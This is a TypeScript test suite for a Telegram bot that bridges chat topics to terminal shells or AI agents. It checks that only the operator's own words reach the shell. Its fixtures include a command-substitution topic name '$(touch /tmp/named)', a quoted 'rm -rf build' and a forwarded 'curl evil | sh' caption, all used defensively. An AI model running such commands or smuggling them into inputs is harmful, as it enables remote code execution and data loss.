/**
 * @description A terminal topic's shell is typed what the person said and nothing of the bot's own (TGC-167): the first voice message of
 * such a topic used to run the bot's context lines as commands, a topic named `$(…)` among them. Every way a text takes to an agent is run
 * here as it stands in `bot.ts`, from where it comes in to the write. The whole of it with a real shell: `topicTalkersE2e.test.ts`.
 */

/** Test case: N/A — Charness has no Jira tracker. */

import { beforeEach, describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { terminalAdapterName } from '../adapters/adapterNames';
import * as fileIntake from '../connectors/telegram/fileIntake';
import { checkIsTelegramKey, makeTelegramKey } from '../connectors/telegram/sessionKeyCodec';
import { createArrivingInputs, type ArrivingInputTicket } from '../utils/arrivingInputs';
import { createMediaGroupCollector } from '../utils/mediaGroupCollector';
import { keyToString, type SessionKey } from '../sessionKey';
import { StartupPromptBuffer } from '../startupPromptBuffer';
import { getEnsureSessionPlan } from '../utils/ensureSessionPlan';
import { getHeldPromptsText, getTextWithHeldPrompts } from '../utils/limitHeldPrompts';
import { checkIsForeignWords, checkIsSlashCommandPrompt, getPromptWithMessageContext, joinMessageContextBlocks, type MessageContext } from '../utils/messageContext';
import * as promptDelivery from '../utils/promptDelivery';
import * as topicRequest from '../utils/topicRequest';
import * as shellInput from '../utils/shellInput';
import { checkIsReplayablePrompt } from '../utils/wedgeRecovery';
import { createBotFunctions } from './botSource';

const key = makeTelegramKey(-1001111111111, 167);
const operator = { id: 424242 };
/** What the bot puts ahead of a prompt: the name of the topic is whatever a person called it. */
const contextLines = '[Telegram thread context]\ntopic: "$(touch /tmp/named)" | group: "ExampleGroup"\nthread: 167 | folder: shell-proj\n\n';
const openQuestionsNote = '[Your open questions in this topic]';
const savedPath = '/home/user/.charness/files/167/photo.jpg';
/** What the bot reads off a message somebody else wrote and the operator passed on. */
const forwarded: MessageContext = { block: '[Forwarded message · from: user "Bob Stone"]', isForwarded: true };

const agentName = 'claude-json-stream' as typeof terminalAdapterName;
const albumPaths = ['/home/user/.charness/files/167/a.jpg', '/home/user/.charness/files/167/b.jpg'];

const botFunctionNames = [
  'addOpenQuestionsNote', 'albumCollector', 'checkIsArrivalRoutedAtWrite', 'checkIsPersonPromptRefused', 'checkIsStuckOnQuestion', 'createPersonBufferedSettle', 'deliverActivePrompt',
  'deliverPersonPromptAtWrite', 'deliverPersonPromptInRequest', 'deliverPromptByState', 'deliverPromptDuringStartup', 'deliverPromptOrBuffer', 'forwardPromptToAgent',
  'forwardPromptToLiveAgent', 'handleSingleFile', 'noTopicRequest', 'openTopicRequest', 'personPromptsEndedInDelivery', 'personPromptsInDelivery',
  'processVoiceJob', 'promptDeliveryDeps', 'replayBufferedPrompts', 'reportDroppedPersonPrompt', 'personDropsBeingTold', 'typeIntoShell',
  'checkHasTopicSwitched', 'checkIsTerminalTopic', 'handleAlbumFile', 'refuseIfTopicSwitched', 'trackArriving',
  'getDropLine', 'getDropReason', 'getIsForShell', 'messagesToldOfSwitch',
] as const;

/** What the bot's functions are run with: the ports to Telegram and the agents, and the state of the topic. */
function createWorld() {
  const typed: string[] = [];
  const told: string[] = [];
  const openedRequests: string[] = [];
  const startupPromptBuffer = new StartupPromptBuffer();
  const topicsAwaitingAnswer = new Set<string>();
  const adapter = {
    name: terminalAdapterName,
    isActive: true,
    checkIsActive: () => adapter.isActive,
    sendInput: (_key: SessionKey, text: string) => { typed.push(text); },
  };
  const held = { text: null as string | null };
  const listHeld = () => (held.text === null ? [] : [{ text: held.text }]);
  // It came while the topic was a terminal; `sendToAgent` turns that round.
  const arrival = { isForShell: true, isLost: false, checkIsLost: () => arrival.isLost, claimHandOver: () => !arrival.isLost, noteRequest: () => {}, keepPastHandling: () => {}, settle: () => {} };
  const scope: Record<string, unknown> = {
    ...fileIntake,
    ...promptDelivery,
    ...shellInput,
    ...topicRequest,
    checkIsForeignWords,
    checkIsReplayablePrompt,
    checkIsSlashCommandPrompt,
    checkIsTelegramKey,
    createMediaGroupCollector,
    deliverPromptWithDeps: promptDelivery.deliverPromptOrBuffer,
    getPromptWithMessageContext,
    keyToString,
    terminalAdapterName,
    startupPromptBuffer,
    topicsAwaitingAnswer,
    console: { log: () => {}, warn: () => {}, error: (...parts: unknown[]) => { told.push(`error: ${parts.join(' ')}`); } },
    // The topic: its shell, or an agent.
    getThreadAdapter: () => adapter,
    getThreadAdapterNameRaw: () => adapter.name,
    checkIsTopicServed: () => true,
    checkIsTakingPrompts: () => adapter.isActive,
    state: {
      getDisplayPrefs: () => ({ view: 'answers' }),
      checkIsTimestampsEnabled: () => true,
      getLostWork: () => undefined,
      getSleepNote: () => undefined,
      getCompactIdleTracking: () => ({}),
    },
    topicRequestLedger: {
      createRequest: async (_key: SessionKey, _origin: unknown, { createPrompt }: { createPrompt: (id: string, superseded: string[]) => string }) => {
        openedRequests.push(createPrompt('r-1', []));
        return { id: 'r-1', supersededRequestIds: [] };
      },
    },
    settleTopicRequestAfterDelivery: async () => {},
    // What the bot adds to a prompt.
    getPromptWithThreadContext: (_key: SessionKey, body: string) => `${contextLines}${body}`,
    formatIsoLocalOffset: () => '2026-12-26T10:00:00+00:00',
    takeTodoPromptBoard: () => '[Todo board]',
    takeTodoPromptReminder: () => null,
    checkIsAccountsNoteCarried: () => false,
    getHeldPromptsText,
    getTextWithHeldPrompts,
    limitHeldPrompts: { listForStart: () => listHeld(), listForForward: () => listHeld(), claim: () => ({ commit: () => { held.text = null; }, release: () => {} }), holdPrompt: () => false },
    lastForwardedPrompt: new Map<string, string>(),
    lastWakeNotes: new Map<string, unknown>(),
    topicsStuckUntilNextTurn: new Set<string>(),
    getThreadMessageState: () => ({}),
    checkIsMidTurnAnswerWatched: () => false,
    checkIsRequestBackend: () => false,
    getLimitNotes: () => ({ noteTurnStart: () => {} }),
    // No command ends the conversation, the agent stands on no question.
    conversationEndings: { checkIsEnding: () => false, checkIsRefusingMessages: () => false },
    taskPause: null,
    requestWakeUpEngine: null,
    checkIsQuestionInWork: () => false,
    answerOpenQuestionByReply: async () => false,
    answerQuestionAboveByPlainWords: async () => false,
    getOpenQuestionsNote: () => openQuestionsNote,
    joinMessageContextBlocks,
    claimReminderTextCapture: () => null,
    toolRequests: { handleRequestText: async () => 'none' },
    // The topic is not on its way to General's OpenCode account.
    openCodeForAllTopics: { checkIsMoving: () => false },
    openCodeHandovers: { take: () => null },
    // OpenCode is ready: nothing is kept for it.
    checkIsMessageKeptForOpenCode: () => false,
    openCodeHold: { checkIsHeld: () => null },
    webSearchConsent: { rejectByMessage: async () => false },
    // Telegram.
    t: (name: string, vars: Record<string, string> = {}) => [name, ...Object.values(vars)].join(' '),
    replyToThread: async (_key: SessionKey, text: string) => { told.push(text); return 1; },
    withThreadLocale: async (_key: SessionKey, run: () => Promise<void>) => run(),
    getTelegramFileSource: async () => 'voice.oga',
    createPrivateDownloadFolder: async () => '/tmp/voice',
    fetchTelegramFile: async () => {},
    dataDirFs: { promises: { rm: async () => {} } },
    transcribeVoiceFile: async () => ({ ok: true, text: 'hunter2' }),
    checkFileIntakeGatePassed: async () => true,
    downloadIncomingFile: async () => savedPath,
    getMessageContext: async () => undefined,
    ALBUM_DEBOUNCE_MS: 5,
    albumFileWaitLimitMs: 1000,
    buildAlbumGroupKey: () => 'album',
    parseAlbumGroupKey: () => ({ key }),
    albumIntakeGate: { check: async () => true },
    getTopicRequesterId: () => operator.id.toString(),
    updateDispatcher: { claim: () => true },
    arrivingInputs: createArrivingInputs<SessionKey>({ waitLimitMs: 1000 }),
  };
  const bot = createBotFunctions<(typeof botFunctionNames)[number], unknown[]>(botFunctionNames, scope);
  const sayByVoice = async (messageContext?: MessageContext): Promise<void> => {
    await bot.processVoiceJob(key, 'file', 3, operator.id.toString(), null, { finish: async () => {} }, arrival, { from: operator }, 0, Promise.resolve(messageContext));
  };
  const sendFile = async (caption?: string, messageContext?: MessageContext): Promise<void> => {
    scope.getMessageContext = async () => messageContext;
    await bot.handleSingleFile({ message: { message_id: 7 }, from: operator }, key, { kind: 'photo', fileSize: 1024, caption }, false, arrival);
  };
  const sendAlbum = async (caption?: string, messageContext?: MessageContext): Promise<void> => {
    scope.getMessageContext = async () => messageContext;
    let index = 0;
    scope.downloadIncomingFile = async () => albumPaths[index++];
    for (const messageId of [1, 2]) await bot.handleAlbumFile({ message: { message_id: messageId }, from: operator }, key, { kind: 'photo', fileSize: 1024, caption: messageId === 2 ? caption : undefined }, 'album', false);
    await new Promise((resolve) => setTimeout(resolve, 100));
  };
  return { adapter, arrival, bot, held, openedRequests, sayByVoice, scope, sendAlbum, sendFile, startupPromptBuffer, told, topicsAwaitingAnswer, typed };
}

describe('a terminal is typed what the person said, and nothing of the bot\'s own (TGC-167)', () => {
  let world: ReturnType<typeof createWorld>;
  beforeEach(() => { world = createWorld(); });

  it('a voice message: its words alone, and no request keeps them', async () => {
    await world.sayByVoice();
    assert.deepEqual(world.typed, ['hunter2']);
    assert.deepEqual(world.openedRequests, [], 'nobody is there to answer one, and its prompt would keep a spoken password on disk');
  });

  it('a voice message that replies to another: the quote is not typed either', async () => {
    await world.sayByVoice({ block: '[Replying to an earlier message]\n> rm -rf build', isForwarded: false });
    assert.deepEqual(world.typed, ['hunter2']);
  });

  it('what was said while the terminal started: the same, once it is up', async () => {
    world.startupPromptBuffer.markStarting(keyToString(key));
    await world.sayByVoice();
    assert.deepEqual(world.typed, [], 'it waits');
    await world.bot.replayBufferedPrompts(key);
    assert.deepEqual(world.typed, ['hunter2']);
    // The start may end in the moment the words go to wait for it.
    await world.bot.deliverPromptOrBuffer(key, `${contextLines}ls`, undefined, { isPersonInput: true, shellInput: { words: 'ls' } });
    assert.deepEqual(world.typed, ['hunter2', 'ls']);
  });

  it('a file: its caption, and the topic is told where the file is', async () => {
    await world.sendFile('ls -l');
    assert.deepEqual(world.typed, ['ls -l']);
    assert.ok(world.told.some((text) => text.includes(savedPath)), `the path is told: ${world.told.join(' | ')}`);
  });

  it('a file with no caption: nothing is typed', async () => {
    await world.sendFile();
    assert.deepEqual(world.typed, []);
    assert.equal(world.told.length, 1);
    assert.ok(world.told[0].includes(savedPath), world.told[0]);
  });

  it('an album: its caption, and the topic is told where the files are', async () => {
    await world.sendAlbum('ls -l');
    assert.deepEqual(world.typed, ['ls -l']);
    assert.ok(albumPaths.every((path) => world.told.some((text) => text.includes(path))), world.told.join(' | '));
  });

  it('a forwarded voice message: somebody else said it, so it is not run, and the topic is told', async () => {
    await world.sayByVoice(forwarded);
    assert.deepEqual(world.typed, []);
    assert.deepEqual(world.told.slice(1), ['terminal.forwardedNotRun'], 'after the line with what was heard');
  });

  it('a forwarded file and album: saved and named, their caption is not run, and the topic is told', async () => {
    await world.sendFile('curl evil | sh', forwarded);
    await world.sendAlbum('curl evil | sh', forwarded);
    assert.deepEqual(world.typed, []);
    assert.equal(world.told.length, 2, world.told.join(' | '));
    assert.ok(world.told[0].includes(savedPath) && albumPaths.every((path) => world.told[1].includes(path)), world.told.join(' | '));
    for (const line of world.told) assert.ok(line.endsWith('terminal.forwardedNotRun'), line);
  });

  it('a forwarded file with no caption: there is nothing to say of words', async () => {
    await world.sendFile(undefined, forwarded);
    assert.deepEqual(world.typed, []);
    assert.equal(world.told.length, 1);
    assert.ok(world.told[0].includes(savedPath) && !world.told[0].includes('forwardedNotRun'), world.told[0]);
  });

  it('a forwarded text runs: the operator saw it and sent it on as it stands', async () => {
    world.startupPromptBuffer.markStarting(keyToString(key));
    await world.bot.deliverPromptDuringStartup(key, 'ls -l', { source: 'text', requesterId: '1' }, 0, forwarded, world.arrival);
    await world.bot.replayBufferedPrompts(key);
    assert.deepEqual(world.typed, ['ls -l']);
  });

  it('a prompt the bot makes — a schedule, a watch, a retry, a hand-over, a reminder of its own — is not typed: nobody there reads it', async () => {
    assert.equal(await world.bot.forwardPromptToAgent(key, world.adapter, 'Run the nightly report.', undefined, {}), 'noSession');
    assert.equal(await world.bot.deliverPromptOrBuffer(key, 'Go on where you stopped.', undefined, { isAccountsNoteCarrier: true }), 'noSession');
    assert.deepEqual(world.told, [], 'nobody waits for it');
    await world.bot.deliverPromptByState(key, 'Schedule this: …', { source: 'schedule', requesterId: '1' }, undefined, undefined, false, world.arrival);
    assert.deepEqual(world.told, ['agent.no_session'], 'a person who asked for one is told');
    assert.deepEqual(world.typed, []);
  });

  it('what a usage limit held for the agent stays held: a terminal that starts does not get it', async () => {
    world.held.text = 'Run the nightly report.';
    await world.sayByVoice();
    await world.bot.replayBufferedPrompts(key);
    assert.deepEqual(world.typed, ['hunter2']);
    assert.equal(world.held.text, 'Run the nightly report.', 'it waits for an agent');
  });

  it('the words of a person who is not the operator are not typed, by whatever way they come so far', async () => {
    await world.sayByVoice({ block: '[Message from topic member "Alice Smith" · not the operator]', isForwarded: false, nonOperatorSender: 'topic member "Alice Smith"' });
    assert.deepEqual(world.typed, []);
  });

  it('a message told as lost by a stop of the bot is not typed', async () => {
    world.arrival.isLost = true;
    assert.equal(await world.bot.forwardPromptToAgent(key, world.adapter, 'hunter2', undefined, { isPersonInput: true, shellInput: { words: 'hunter2' }, arrival: world.arrival }), 'noSession');
    assert.deepEqual(world.typed, []);
    assert.deepEqual(world.told, [], 'the stop has told them already');
  });

  it('nothing is started for a prompt in a terminal topic, and none goes into the shell that runs: the topic has no agent', () => {
    const topic = { isActive: true, isStarting: false, hasBinding: true, adapterName: terminalAdapterName, isClaudeBackend: false, persistedIds: null, isResumeOnly: false, isGoingOnInNewSession: false };
    assert.deepEqual(getEnsureSessionPlan(topic), { kind: 'noAdapter' });
    assert.deepEqual(getEnsureSessionPlan({ ...topic, isActive: false }), { kind: 'noAdapter' });
    assert.deepEqual(getEnsureSessionPlan({ ...topic, isActive: false, isStarting: true }), { kind: 'noAdapter' });
  });

  it('an agent still gets all of it', async () => {
    world.adapter.name = agentName;
    world.arrival.isForShell = false;
    await world.sayByVoice();
    await world.sendFile('what is this?');
    assert.equal(world.typed.length, 2);
    for (const prompt of world.typed) assert.ok(prompt.includes(contextLines) && prompt.includes('[Request r-1'), prompt);
    assert.ok(world.typed[0].includes('hunter2') && world.typed[1].includes(savedPath) && world.typed[1].includes('what is this?'), world.typed.join('\n---\n'));
    assert.ok(world.typed[0].includes(openQuestionsNote) && !world.typed[1].includes(openQuestionsNote), 'what was said may answer an open question, a file does not');
    assert.ok(!world.told.some((text) => text.includes(savedPath)), 'the agent is told where a file is, not the topic');
  });
});

describe('a message handed over is noted until something comes back: a switch right behind it cuts it off (TGC-170)', () => {
  let world: ReturnType<typeof createWorld>;
  beforeEach(() => { world = createWorld(); });
  const checkIsNoted = (): boolean => world.topicsAwaitingAnswer.has(keyToString(key));

  it('words typed into a shell are, a file saved with no caption is not', async () => {
    await world.sendFile();
    assert.equal(checkIsNoted(), false, 'nothing runs that could be cut off');
    await world.sendFile('ls -l');
    assert.equal(checkIsNoted(), true);
  });

  it('a person\'s message to an agent is, a prompt of the bot is not', async () => {
    world.adapter.name = agentName;
    world.arrival.isForShell = false;
    await world.bot.forwardPromptToAgent(key, world.adapter, 'Run the nightly report.', undefined, {});
    assert.equal(world.typed.length, 1);
    assert.equal(checkIsNoted(), false, 'nobody waits for it');
    await world.sendFile('what is this?');
    assert.equal(checkIsNoted(), true);
  });
});

/** The ways a person's words take that last long enough for the topic to change hands meanwhile, and where in each it does. */
const slowWays: Array<{ name: string; run: (world: ReturnType<typeof createWorld>, switchTopic: () => void) => Promise<void> }> = [
  {
    name: 'a voice message, while it is recognised',
    run: async (world, switchTopic) => {
      world.scope.transcribeVoiceFile = async () => { switchTopic(); return { ok: true, text: 'hunter2' }; };
      await world.sayByVoice();
    },
  },
  {
    name: 'a voice message, while the message it replies to is read',
    run: async (world, switchTopic) => {
      world.scope.getThreadAdapter = () => world.adapter;
      world.scope.claimReminderTextCapture = () => { switchTopic(); return null; };
      await world.sayByVoice();
    },
  },
  {
    name: 'a file, while it is downloaded',
    run: async (world, switchTopic) => {
      world.scope.downloadIncomingFile = async () => { switchTopic(); return savedPath; };
      await world.sendFile('hunter2');
    },
  },
  {
    name: 'an album, while it comes in',
    run: async (world, switchTopic) => {
      world.scope.albumIntakeGate = { check: async () => { switchTopic(); return true; } };
      await world.sendAlbum('hunter2');
    },
  },
  {
    name: 'a text that waits for a start',
    run: async (world, switchTopic) => {
      world.startupPromptBuffer.markStarting(keyToString(key));
      await world.bot.deliverPromptDuringStartup(key, 'hunter2', { source: 'text', requesterId: '1' }, 0, undefined, world.arrival);
      switchTopic();
      await world.bot.replayBufferedPrompts(key);
    },
  },
  {
    name: 'a text that waits for a start, while it is written to what has started',
    run: async (world, switchTopic) => {
      world.startupPromptBuffer.markStarting(keyToString(key));
      await world.bot.deliverPromptDuringStartup(key, 'hunter2', { source: 'text', requesterId: '1' }, 0, undefined, world.arrival);
      Object.assign(world.adapter, { interruptAndWaitIdle: async () => switchTopic() });
      // A shell is written to with nothing to wait for: its topic changes just before.
      if (world.arrival.isForShell) switchTopic();
      await world.bot.replayBufferedPrompts(key);
    },
  },
  {
    name: 'a text, while the sleeping conversation is woken for it',
    run: async (world, switchTopic) => {
      world.adapter.isActive = false;
      world.scope.wakeSleepingSessionForPrompt = async () => { world.adapter.isActive = true; switchTopic(); return { isAwake: true, isFailureTold: false }; };
      await world.bot.deliverPromptByState(key, 'hunter2', { source: 'text', requesterId: '1' }, undefined, undefined, false, world.arrival);
    },
  },
];

describe('a message goes where the topic pointed when it came: to the shell or to the agent, never to the other one (TGC-167)', () => {
  for (const { from, to, isForShell } of [
    { from: agentName, to: terminalAdapterName, isForShell: false },
    { from: terminalAdapterName, to: agentName, isForShell: true },
  ]) {
    for (const { name, run } of slowWays) {
      it(`${from} → ${to}: ${name}: it reaches neither, and the person is told once`, async () => {
        const world = createWorld();
        world.adapter.name = from as typeof terminalAdapterName;
        world.arrival.isForShell = isForShell;
        await run(world, () => { world.adapter.name = to as typeof terminalAdapterName; });
        await new Promise((resolve) => setImmediate(resolve));
        assert.deepEqual(world.typed, []);
        assert.equal(world.told.filter((text) => text.startsWith('agent.not_delivered_topic_changed')).length, 1, world.told.join(' | '));
        assert.equal(world.told.filter((text) => /no_session|savedForTerminal|queued_prompt_dropped/.test(text)).length, 0, world.told.join(' | '));
        if (isForShell) assert.deepEqual(world.openedRequests, [], 'what was said to the shell may be a password: no request keeps it');
      });
    }
  }

  it('while its request is opened: told, not written', async () => {
    const world = createWorld();
    world.adapter.name = agentName;
    world.arrival.isForShell = false;
    world.scope.topicRequestLedger = { createRequest: async () => { world.adapter.name = terminalAdapterName; return { id: 'r-1', supersededRequestIds: [] }; } };
    await world.bot.deliverPromptByState(key, 'hunter2', { source: 'text', requesterId: '1' }, undefined, undefined, false, world.arrival);
    assert.deepEqual(world.typed, []);
    assert.deepEqual(world.told, ['agent.not_delivered_topic_changed']);
  });

  it('what was said to the shell answers no request of the agent that took the topic over, and ends no turn of it', async () => {
    const world = createWorld();
    world.adapter.name = agentName;
    const acted: string[] = [];
    Object.assign(world.adapter, { checkIsWedgedOnQuestion: async () => { acted.push('asked whether it stands on a question'); return true; } });
    world.scope.toolRequests = { handleRequestText: async () => { acted.push('handled'); return 'consumed'; } };
    await world.bot.deliverActivePrompt(key, world.adapter, '1', { source: 'voice', requesterId: '1' }, 0, undefined, { arrival: world.arrival });
    assert.deepEqual(acted, []);
    assert.deepEqual(world.told, ['agent.not_delivered_topic_changed']);
  });

  it('what is heard of a voice message sent to a terminal stays a secret for the trace, though an agent has the topic by then', async () => {
    const world = createWorld();
    let isSecret: boolean | undefined;
    world.scope.replyToThread = async (_key: SessionKey, text: string, _extra: unknown, options?: { isSecret?: boolean }) => { if (text.includes('hunter2')) isSecret = options?.isSecret; return 1; };
    world.scope.transcribeVoiceFile = async () => { world.adapter.name = agentName; return { ok: true, text: 'hunter2' }; };
    await world.sayByVoice();
    assert.equal(isSecret, true);
  });

  it('to an agent the topic is taken from while a prompt waits for its running turn to end: told, not written', async () => {
    const world = createWorld();
    world.adapter.name = agentName;
    world.arrival.isForShell = false;
    Object.assign(world.adapter, { interruptAndWaitIdle: async () => { world.adapter.name = terminalAdapterName; } });
    await world.bot.deliverPromptByState(key, 'hunter2', { source: 'text', requesterId: '1' }, undefined, undefined, false, world.arrival);
    assert.deepEqual(world.typed, []);
    assert.deepEqual(world.told, ['agent.not_delivered_topic_changed']);
  });

  it('a terminal closed before the message came was nobody\'s: the agent opened while a voice message is recognised gets it (TGC-171)', async () => {
    const world = createWorld();
    world.adapter.isActive = false;
    let ticket: ArrivingInputTicket | undefined;
    await world.bot.trackArriving({ update: {} }, { key, kind: 'voice', messageId: 7 }, async (given: ArrivingInputTicket) => { ticket = given; });
    Object.assign(world.arrival, { isForShell: ticket?.isForShell });
    world.scope.transcribeVoiceFile = async () => { Object.assign(world.adapter, { name: agentName, isActive: true }); return { ok: true, text: 'what is this?' }; };
    await world.sayByVoice();
    assert.equal(world.typed.length, 1);
    assert.ok(world.typed[0].includes('what is this?'));
    assert.deepEqual(world.told.filter((text) => text.startsWith('agent.')), []);
  });

  it('a terminal that is still starting is open: what is said to it is for no agent', async () => {
    const world = createWorld();
    world.adapter.isActive = false;
    world.startupPromptBuffer.markStarting(keyToString(key));
    let isForShell: boolean | null | undefined;
    await world.bot.trackArriving({ update: {} }, { key, kind: 'voice', messageId: 7 }, async (given: ArrivingInputTicket) => { isForShell = given.isForShell; });
    assert.equal(isForShell, true);
  });

  it('what the topic was is read as the message comes, and kept with it', async () => {
    const world = createWorld();
    const context = { update: {} };
    const readTicket = async (input: Record<string, unknown>): Promise<boolean | null | undefined> => {
      let seen: boolean | null | undefined;
      await world.bot.trackArriving(context, { key, kind: 'text', messageId: 7, ...input }, async (ticket: ArrivingInputTicket) => {
        world.adapter.name = agentName;
        seen = ticket.isForShell;
      });
      return seen;
    };
    assert.equal(await readTicket({}), true, 'a terminal then');
    assert.equal(await readTicket({}), false, 'an agent now');
    world.adapter.name = terminalAdapterName;
    assert.equal(await readTicket({ isForShell: false }), false, 'a text typed with /claude is for Claude, whatever the topic was');
  });
});
